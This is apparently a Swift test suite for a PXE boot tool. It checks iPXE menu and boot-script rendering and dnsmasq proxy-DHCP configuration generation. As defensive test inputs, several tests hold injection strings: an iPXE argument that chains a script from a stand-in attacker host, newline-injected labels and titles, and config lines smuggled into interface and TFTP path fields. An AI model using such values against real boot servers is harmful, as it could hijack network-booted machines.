import Foundation
import Testing
@testable import PXECore

@Suite("iPXE script rendering")
struct IPXERendererTests {
    private let endpoint: HTTPServerEndpoint

    init() throws {
        endpoint = try HTTPServerEndpoint(address: IPv4Address("192.168.50.10"), port: 8080)
    }

    @Test("Menu scripts contain deterministic chain targets and a local fallback")
    func menuScript() throws {
        let entries = [
            try IPXEMenuEntry(
                id: "ubuntu",
                title: "Ubuntu 26.04",
                subtitle: "UEFI and BIOS",
                scriptPath: ManagedRelativePath("boot/image/ubuntu.ipxe")
            ),
            try IPXEMenuEntry(
                id: "windows-11",
                title: "Windows 11",
                scriptPath: ManagedRelativePath("boot/image/windows-11.ipxe")
            ),
        ]

        let script = try IPXEScriptRenderer.renderMenu(
            endpoint: endpoint,
            entries: entries,
            defaultEntryID: "ubuntu"
        )
        #expect(script.hasPrefix("#!ipxe\n"))
        #expect(script.contains("choose --timeout 8000 --default ubuntu"))
        #expect(script.contains("chain http://192.168.50.10:8080/boot/image/ubuntu.ipxe"))
        for entry in entries {
            let route = endpoint.url(for: entry.scriptPath)
            #expect(script.contains(":\(entry.id)\nchain \(route) || goto failed\nexit 0\n"))
        }
        #expect(script.contains(":local\nexit 0"))
    }

    @Test("Legacy capture scripts avoid optional iPXE menu commands")
    func legacyCaptureMenuScript() throws {
        let entry = try IPXEMenuEntry(
            id: "ubuntu",
            title: "Ubuntu 26.04",
            allowedFirmware: [.legacyBIOS],
            scriptPath: ManagedRelativePath("boot/profile/ubuntu.ipxe")
        )
        let script = try IPXEScriptRenderer.renderLegacyCaptureMenu(
            endpoint: endpoint,
            entries: [entry],
            defaultEntryID: "ubuntu"
        )
        let route = "http://192.168.50.10:8080/boot/profile/ubuntu.ipxe"
        #expect(script.contains("chain \(route) || goto failed\nexit 0\n"))
        #expect(!script.contains("iseq "))
        #expect(!script.contains("menu "))
        #expect(!script.contains("choose "))
    }

    @Test("Legacy capture exits locally when its exact default is UEFI only")
    func legacyCaptureRequiresCompatibleDefault() throws {
        let bios = try IPXEMenuEntry(
            id: "bios", title: "Recovery", allowedFirmware: [.legacyBIOS],
            scriptPath: ManagedRelativePath("boot/profile/recovery.ipxe")
        )
        let uefi = try IPXEMenuEntry(
            id: "uefi", title: "Installer", allowedFirmware: [.uefiX64],
            scriptPath: ManagedRelativePath("boot/profile/install.ipxe")
        )
        let script = try IPXEScriptRenderer.renderLegacyCaptureMenu(
            endpoint: endpoint, entries: [bios, uefi], defaultEntryID: uefi.id
        )
        #expect(!script.contains("chain "))
        #expect(script.contains("no compatible capture profile"))
        #expect(script.hasSuffix("exit 0\n"))
    }

    @Test("Menu entries are advertised only to compatible BIOS or UEFI clients")
    func firmwareFilteredMenuScript() throws {
        let biosOnly = try IPXEMenuEntry(
            id: "bios-only",
            title: "BIOS recovery",
            allowedFirmware: [.legacyBIOS],
            scriptPath: ManagedRelativePath("boot/profile/bios.ipxe")
        )
        let uefiOnly = try IPXEMenuEntry(
            id: "uefi-only",
            title: "UEFI installer",
            allowedFirmware: [.uefiX64],
            scriptPath: ManagedRelativePath("boot/profile/uefi.ipxe")
        )
        let shared = try IPXEMenuEntry(
            id: "shared",
            title: "Shared tools",
            allowedFirmware: [.legacyBIOS, .uefiX64],
            scriptPath: ManagedRelativePath("boot/profile/shared.ipxe")
        )

        let script = try IPXEScriptRenderer.renderMenu(
            endpoint: endpoint,
            entries: [biosOnly, uefiOnly, shared],
            defaultEntryID: uefiOnly.id
        )
        let biosStart = try #require(script.range(of: ":menu_pcbios\n"))
        let uefiStart = try #require(script.range(of: ":menu_uefi_x64\n"))
        let unsupportedStart = try #require(script.range(of: ":menu_unsupported\n"))
        let entryLabelsStart = try #require(script.range(of: "\n:bios-only\n"))
        let biosMenu = script[biosStart.lowerBound..<uefiStart.lowerBound]
        let uefiMenu = script[uefiStart.lowerBound..<unsupportedStart.lowerBound]
        let unsupportedMenu = script[unsupportedStart.lowerBound..<entryLabelsStart.lowerBound]

        #expect(script.contains("iseq ${platform} pcbios && goto menu_pcbios ||"))
        #expect(script.contains(
            "iseq ${platform} efi && iseq ${buildarch} x86_64 && goto menu_uefi_x64 ||"
        ))
        #expect(biosMenu.contains("item bios-only"))
        #expect(biosMenu.contains("item shared"))
        #expect(!biosMenu.contains("item uefi-only"))
        #expect(biosMenu.contains("--default local"))
        #expect(uefiMenu.contains("item uefi-only"))
        #expect(uefiMenu.contains("item shared"))
        #expect(!uefiMenu.contains("item bios-only"))
        #expect(uefiMenu.contains("--default uefi-only"))
        #expect(!unsupportedMenu.contains("item bios-only"))
        #expect(!unsupportedMenu.contains("item uefi-only"))
        #expect(!unsupportedMenu.contains("item shared"))
        #expect(unsupportedMenu.contains("--default local"))
    }

    @Test("Menu entries reject empty or duplicated firmware policy")
    func invalidFirmwarePolicy() throws {
        #expect(throws: IPXERenderError.self) {
            _ = try IPXEMenuEntry(
                id: "empty",
                title: "Empty",
                allowedFirmware: [],
                scriptPath: ManagedRelativePath("boot/profile/empty.ipxe")
            )
        }
        #expect(throws: IPXERenderError.self) {
            _ = try IPXEMenuEntry(
                id: "duplicate",
                title: "Duplicate",
                allowedFirmware: [.legacyBIOS, .legacyBIOS],
                scriptPath: ManagedRelativePath("boot/profile/duplicate.ipxe")
            )
        }
    }

    @Test("Linux paths are encoded and arguments cannot inject commands")
    func linuxScript() throws {
        let entry = try IPXEBootEntry(
            id: "ubuntu",
            title: "Ubuntu",
            payload: .linux(
                kernel: try ManagedRelativePath("assets/image one/vmlinuz"),
                initrds: [try ManagedRelativePath("assets/image one/initrd")],
                arguments: ["ip=dhcp", "boot=casper"]
            )
        )
        let script = try IPXEScriptRenderer.renderBootScript(endpoint: endpoint, entry: entry)
        #expect(script.contains("image%20one/vmlinuz"))
        #expect(script.contains("initrd=initrd ip=dhcp boot=casper"))
        #expect(script.contains("boot || goto failed\nexit 0\n"))

        do {
            _ = try IPXEBootEntry(
                id: "bad\nshell",
                title: "Unsafe",
                payload: .chain(script: ManagedRelativePath("boot/menu.ipxe"))
            )
            Issue.record("Injected labels should be rejected")
        } catch {
            #expect(error is IPXERenderError)
        }
    }

    @Test("Secure Boot Linux installs the distribution shim after loading exact payloads")
    func secureBootLinuxScript() throws {
        let entry = try IPXEBootEntry(
            id: "ubuntu-secure",
            title: "Ubuntu 24.04.4 Secure Boot",
            payload: .secureBootLinux(
                kernel: try ManagedRelativePath("assets/ubuntu/casper/vmlinuz"),
                initrds: [try ManagedRelativePath("assets/ubuntu/casper/initrd")],
                shim: try ManagedRelativePath("assets/ubuntu/EFI/boot/bootx64.efi"),
                arguments: ["ip=dhcp", "boot=casper"]
            )
        )

        let script = try IPXEScriptRenderer.renderBootScript(endpoint: endpoint, entry: entry)
        let kernel = try #require(script.range(of: "kernel http://192.168.50.10:8080/assets/ubuntu/casper/vmlinuz"))
        let initrd = try #require(script.range(of: "initrd --name initrd http://192.168.50.10:8080/assets/ubuntu/casper/initrd"))
        let shim = try #require(script.range(of: "shim http://192.168.50.10:8080/assets/ubuntu/EFI/boot/bootx64.efi"))
        let boot = try #require(script.range(of: "boot || goto failed"))
        #expect(kernel.lowerBound < initrd.lowerBound)
        #expect(initrd.lowerBound < shim.lowerBound)
        #expect(shim.lowerBound < boot.lowerBound)
        #expect(script.contains("boot || goto failed\nexit 0\n"))
    }

    @Test("A returning chain stops before the failure menu")
    func chainedScriptReturn() throws {
        let path = try ManagedRelativePath("boot/profile/recovery.ipxe")
        let entry = try IPXEBootEntry(id: "tools", title: "Tools", payload: .chain(script: path))
        let script = try IPXEScriptRenderer.renderBootScript(endpoint: endpoint, entry: entry)
        #expect(script.contains("chain \(endpoint.url(for: path)) || goto failed\nexit 0\n"))
        #expect(script.contains(":failed\necho Boot failed"))
    }

    @Test("Linux arguments reject iPXE control-flow tokens")
    func linuxArgumentInjection() throws {
        for argument in [
            "x ; chain http://attacker.invalid/evil.ipxe ; y",
            ";",
            "&&",
            "||",
            "#comment",
            "console=ttyS0\tchain",
            "console=écran",
        ] {
            let payloads: [IPXEBootPayload] = [
                .linux(
                    kernel: try ManagedRelativePath("assets/ubuntu/casper/vmlinuz"),
                    initrds: [try ManagedRelativePath("assets/ubuntu/casper/initrd")],
                    arguments: [argument]
                ),
                .secureBootLinux(
                    kernel: try ManagedRelativePath("assets/ubuntu/casper/vmlinuz"),
                    initrds: [try ManagedRelativePath("assets/ubuntu/casper/initrd")],
                    shim: try ManagedRelativePath("assets/ubuntu/EFI/boot/bootx64.efi"),
                    arguments: [argument]
                ),
            ]
            for payload in payloads {
                let entry = try IPXEBootEntry(
                    id: "unsafe-argument",
                    title: "Unsafe argument",
                    payload: payload
                )
                #expect(throws: IPXERenderError.self) {
                    try IPXEScriptRenderer.renderBootScript(endpoint: endpoint, entry: entry)
                }
            }
        }
    }

    @Test("Display text is quoted and line-based script injection is rejected")
    func escaping() throws {
        let entry = try IPXEMenuEntry(
            id: "quoted",
            title: "Ubuntu \"rescue\" || shell",
            scriptPath: ManagedRelativePath("boot/image/rescue.ipxe")
        )
        let script = try IPXEScriptRenderer.renderMenu(endpoint: endpoint, entries: [entry])
        #expect(script.contains(#"item quoted "Ubuntu \"rescue\" || shell""#))

        do {
            _ = try IPXEMenuEntry(
                id: "unsafe",
                title: "Ubuntu\nshell",
                scriptPath: ManagedRelativePath("boot/image/rescue.ipxe")
            )
            Issue.record("Newline injection should be rejected")
        } catch {
            #expect(error is IPXERenderError)
        }
    }

    @Test("wimboot files receive explicit destination names")
    func windowsScript() throws {
        let files = [
            try WIMBootFile(source: ManagedRelativePath("assets/win/bootmgr"), destinationName: "bootmgr"),
            try WIMBootFile(source: ManagedRelativePath("assets/win/boot/bcd"), destinationName: "BCD"),
            try WIMBootFile(source: ManagedRelativePath("assets/win/sources/boot.wim"), destinationName: "boot.wim"),
        ]
        let entry = try IPXEBootEntry(
            id: "windows",
            title: "Windows",
            payload: .windows(wimboot: ManagedRelativePath("boot/wimboot"), files: files)
        )
        let script = try IPXEScriptRenderer.renderBootScript(endpoint: endpoint, entry: entry)
        #expect(script.contains("kernel http://192.168.50.10:8080/boot/wimboot"))
        #expect(script.contains("initrd --name boot.wim http://192.168.50.10:8080/assets/win/sources/boot.wim boot.wim"))
        #expect(script.contains("boot || goto failed\nexit 0\n"))
    }
}

@Suite("dnsmasq proxy configuration")
struct DNSMasqRendererTests {
    @Test("Renderer is proxy-only, firmware-aware, and breaks iPXE loops")
    func rendersSafeProxyConfiguration() throws {
        let configuration = try DNSMasqProxyConfiguration(
            interfaceName: "en8",
            subnet: IPv4Subnet(cidr: "192.168.50.0/24"),
            serverAddress: IPv4Address("192.168.50.10"),
            tftpRootPath: "/Library/Application Support/PXE Studio/tftp",
            biosBootstrap: ManagedRelativePath("undionly.kpxe"),
            uefiBootstrap: ManagedRelativePath("snponly-shim.efi"),
            uefiFallbackBootstrap: ManagedRelativePath("ipxe-shim.efi"),
            menuScript: ManagedRelativePath("boot/menu.ipxe")
        )
        let rendered = DNSMasqConfigRenderer.render(configuration)

        #expect(rendered.contains("port=0"))
        #expect(rendered.contains("dhcp-range=192.168.50.0,proxy,255.255.255.0"))
        #expect(rendered.contains("dhcp-match=set:ipxe,175"))
        #expect(rendered.contains("option:client-arch,0"))
        #expect(rendered.contains("option:client-arch,7"))
        #expect(rendered.contains("option:client-arch,9"))
        #expect(rendered.contains("dhcp-boot=tag:ipxe,http://192.168.50.10:8080/boot/menu.ipxe"))
        #expect(rendered.contains("user=_pxestudio"))
        #expect(rendered.contains("group=_pxestudio"))
        #expect(rendered.contains("enable-tftp"))
        #expect(!rendered.contains("tftp-secure"))
        #expect(!rendered.contains("dhcp-authoritative"))
    }

    @Test("the user-level lane omits the privilege drop and the TFTP bind")
    func rendersUserLaneConfiguration() throws {
        let configuration = try DNSMasqProxyConfiguration(
            interfaceName: "en8",
            subnet: IPv4Subnet(cidr: "192.168.50.0/24"),
            serverAddress: IPv4Address("192.168.50.10"),
            tftpRootPath: "/tmp/user-lane-tftp",
            httpPort: 9090,
            biosBootstrap: ManagedRelativePath("undionly.kpxe"),
            uefiBootstrap: ManagedRelativePath("snponly-unsigned.efi"),
            menuScript: ManagedRelativePath("boot/menu.ipxe"),
            serviceUserName: "",
            serviceGroupName: "",
            runsWithoutPrivileges: true
        )
        let rendered = DNSMasqConfigRenderer.render(configuration)
        #expect(!rendered.contains("user="))
        #expect(!rendered.contains("group="))
        #expect(!rendered.contains("enable-tftp"))
        #expect(!rendered.contains("tftp-root="))
        // The sandboxed lane cannot create the ICMP raw socket.
        #expect(rendered.contains("no-ping"))
        #expect(rendered.contains("dhcp-range=192.168.50.0,proxy,255.255.255.0"))
        #expect(rendered.contains("dhcp-boot=tag:ipxe,http://192.168.50.10:9090/boot/menu.ipxe"))
        #expect(rendered.contains("pxe-service=tag:ipxe,X86-64_EFI"))
        // The user lane declares the no-drop identity explicitly; a
        // mixed state must not render.
        #expect(throws: DNSMasqConfigurationError.invalidServiceIdentity("_pxestudio:")) {
            _ = try DNSMasqProxyConfiguration(
                interfaceName: "en8",
                subnet: IPv4Subnet(cidr: "192.168.50.0/24"),
                serverAddress: IPv4Address("192.168.50.10"),
                tftpRootPath: "/tmp/user-lane-tftp",
                biosBootstrap: ManagedRelativePath("undionly.kpxe"),
                uefiBootstrap: ManagedRelativePath("snponly-unsigned.efi"),
                menuScript: ManagedRelativePath("boot/menu.ipxe"),
                serviceUserName: "_pxestudio",
                serviceGroupName: "",
                runsWithoutPrivileges: true
            )
        }
        #expect(throws: DNSMasqConfigurationError.invalidServiceIdentity(":")) {
            _ = try DNSMasqProxyConfiguration(
                interfaceName: "en8",
                subnet: IPv4Subnet(cidr: "192.168.50.0/24"),
                serverAddress: IPv4Address("192.168.50.10"),
                tftpRootPath: "/tmp/user-lane-tftp",
                biosBootstrap: ManagedRelativePath("undionly.kpxe"),
                uefiBootstrap: ManagedRelativePath("snponly-unsigned.efi"),
                menuScript: ManagedRelativePath("boot/menu.ipxe"),
                serviceUserName: "",
                serviceGroupName: "",
                runsWithoutPrivileges: false
            )
        }
    }

    @Test("the privileged-spawn lane drops to the operator account and keeps TFTP off")
    func rendersPrivilegedSpawnDropLane() throws {
        let configuration = try DNSMasqProxyConfiguration(
            interfaceName: "en8",
            subnet: IPv4Subnet(cidr: "192.168.50.0/24"),
            serverAddress: IPv4Address("192.168.50.10"),
            tftpRootPath: "/tmp/runner-lane-tftp",
            biosBootstrap: ManagedRelativePath("undionly.kpxe"),
            uefiBootstrap: ManagedRelativePath("snponly-unsigned.efi"),
            menuScript: ManagedRelativePath("boot/menu.ipxe"),
            dropsToUserAccount: ("terry", "staff")
        )
        let rendered = DNSMasqConfigRenderer.render(configuration)
        // The runner spawns dnsmasq as root (BPF opens before the drop), then
        // dnsmasq drops to the operator's account for the file plane.
        #expect(rendered.contains("user=terry"))
        #expect(rendered.contains("group=staff"))
        #expect(rendered.contains("no-ping"))
        // TFTP stays on the mini-TFTP runner; this lane is proxyDHCP only.
        #expect(!rendered.contains("enable-tftp"))
        #expect(!rendered.contains("tftp-root="))
        #expect(rendered.contains("dhcp-range=192.168.50.0,proxy,255.255.255.0"))
        #expect(rendered.contains("dhcp-boot=tag:ipxe,http://192.168.50.10:8080/boot/menu.ipxe"))
        #expect(rendered.contains("pxe-service=tag:ipxe,X86-64_EFI"))
        // The drop identity must be complete and printable, and it must not
        // combine with the no-drop user lane.
        #expect(throws: DNSMasqConfigurationError.invalidServiceIdentity(":staff")) {
            _ = try DNSMasqProxyConfiguration(
                interfaceName: "en8",
                subnet: IPv4Subnet(cidr: "192.168.50.0/24"),
                serverAddress: IPv4Address("192.168.50.10"),
                tftpRootPath: "/tmp/runner-lane-tftp",
                biosBootstrap: ManagedRelativePath("undionly.kpxe"),
                uefiBootstrap: ManagedRelativePath("snponly-unsigned.efi"),
                menuScript: ManagedRelativePath("boot/menu.ipxe"),
                dropsToUserAccount: ("", "staff")
            )
        }
        #expect(throws: DNSMasqConfigurationError.self) {
            _ = try DNSMasqProxyConfiguration(
                interfaceName: "en8",
                subnet: IPv4Subnet(cidr: "192.168.50.0/24"),
                serverAddress: IPv4Address("192.168.50.10"),
                tftpRootPath: "/tmp/runner-lane-tftp",
                biosBootstrap: ManagedRelativePath("undionly.kpxe"),
                uefiBootstrap: ManagedRelativePath("snponly-unsigned.efi"),
                menuScript: ManagedRelativePath("boot/menu.ipxe"),
                serviceUserName: "",
                serviceGroupName: "",
                runsWithoutPrivileges: true,
                dropsToUserAccount: ("terry", "staff")
            )
        }
    }

    @Test("Renderer configuration rejects interface injection and off-subnet servers")
    func rejectsUnsafeConfiguration() throws {
        let subnet = try IPv4Subnet(cidr: "10.0.0.0/24")
        do {
            _ = try DNSMasqProxyConfiguration(
                interfaceName: "en0\ninterface=en1",
                subnet: subnet,
                serverAddress: IPv4Address("10.0.0.10"),
                tftpRootPath: "/tmp/tftp",
                biosBootstrap: ManagedRelativePath("undionly.kpxe"),
                uefiBootstrap: ManagedRelativePath("snponly.efi"),
                menuScript: ManagedRelativePath("boot/menu.ipxe")
            )
            Issue.record("Injected interface should be rejected")
        } catch {
            #expect(error is DNSMasqConfigurationError)
        }

        #expect(throws: DNSMasqConfigurationError.self) {
            _ = try DNSMasqProxyConfiguration(
                interfaceName: "en0",
                subnet: subnet,
                serverAddress: IPv4Address("10.0.0.10"),
                tftpRootPath: "/tmp/tftp",
                biosBootstrap: ManagedRelativePath("undionly.kpxe"),
                uefiBootstrap: ManagedRelativePath("snponly.efi"),
                menuScript: ManagedRelativePath("boot/menu.ipxe"),
                serviceUserName: "root",
                serviceGroupName: "wheel"
            )
        }

        do {
            _ = try DNSMasqProxyConfiguration(
                interfaceName: "en0",
                subnet: subnet,
                serverAddress: IPv4Address("10.0.1.10"),
                tftpRootPath: "/tmp/tftp",
                biosBootstrap: ManagedRelativePath("undionly.kpxe"),
                uefiBootstrap: ManagedRelativePath("snponly.efi"),
                menuScript: ManagedRelativePath("boot/menu.ipxe")
            )
            Issue.record("Off-subnet server should be rejected")
        } catch {
            #expect(error is DNSMasqConfigurationError)
        }

        do {
            _ = try DNSMasqProxyConfiguration(
                interfaceName: "en0",
                subnet: subnet,
                serverAddress: IPv4Address("10.0.0.10"),
                tftpRootPath: "/tmp/tftp\nlog-facility=/tmp/stolen",
                biosBootstrap: ManagedRelativePath("undionly.kpxe"),
                uefiBootstrap: ManagedRelativePath("snponly.efi"),
                menuScript: ManagedRelativePath("boot/menu.ipxe")
            )
            Issue.record("Injected configuration lines should be rejected")
        } catch {
            #expect(error is DNSMasqConfigurationError)
        }
    }
}
